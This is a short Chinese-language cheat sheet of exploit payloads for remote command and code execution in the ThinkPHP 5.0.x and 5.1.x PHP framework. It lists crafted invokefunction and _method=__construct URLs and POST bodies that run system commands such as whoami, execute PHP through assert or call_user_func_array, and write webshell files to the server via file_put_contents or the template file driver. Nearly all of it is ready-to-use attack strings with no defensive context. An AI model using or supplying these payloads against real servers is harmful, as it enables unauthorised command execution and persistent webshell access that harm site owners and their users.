1.远程命令执行exp:
http://localhost:9096/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=whoami

version:5.0.0~5.0.23xexp:
http://127.0.0.1/index.php?s=captcha

post_poc1：_method=__construct&filter[]=system&method=get&get[]=whoami
post_poc2：_method=__construct&filter[]=system&method=get&server[REQUEST_METHOD]=whoami

2.远程代码执行
http://localhost:9096/public/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1 #执行代码phpinfo()

http://127.0.0.1/index.php?s=index/think\request/input?data[]=phpinfo()&filter=assert #5.1.x版本执行phpinfo()

http://127.0.0.1/index.php?s=index/\think\Container/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1  #5.1.x版本

http://127.0.0.1/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=assert&vars[1][]=phpinfo()  #5.0.x版本


3.写shell

http://127.0.0.1/index.php?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=file_put_contents&vars[1][]=***.php&vars[1][]=***
http://127.0.0.1/index.php?s=index/\think\template\driver\file/write?cacheFile=shell.php&content=<?php%20phpinfo();?>
http://localhost:9096/public/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=echo "<?php phpinfo();?>" >>2.php

PS： 路径未必都是index.php？s= index/***，也有可能http://127.0.0.1/?s=home/****
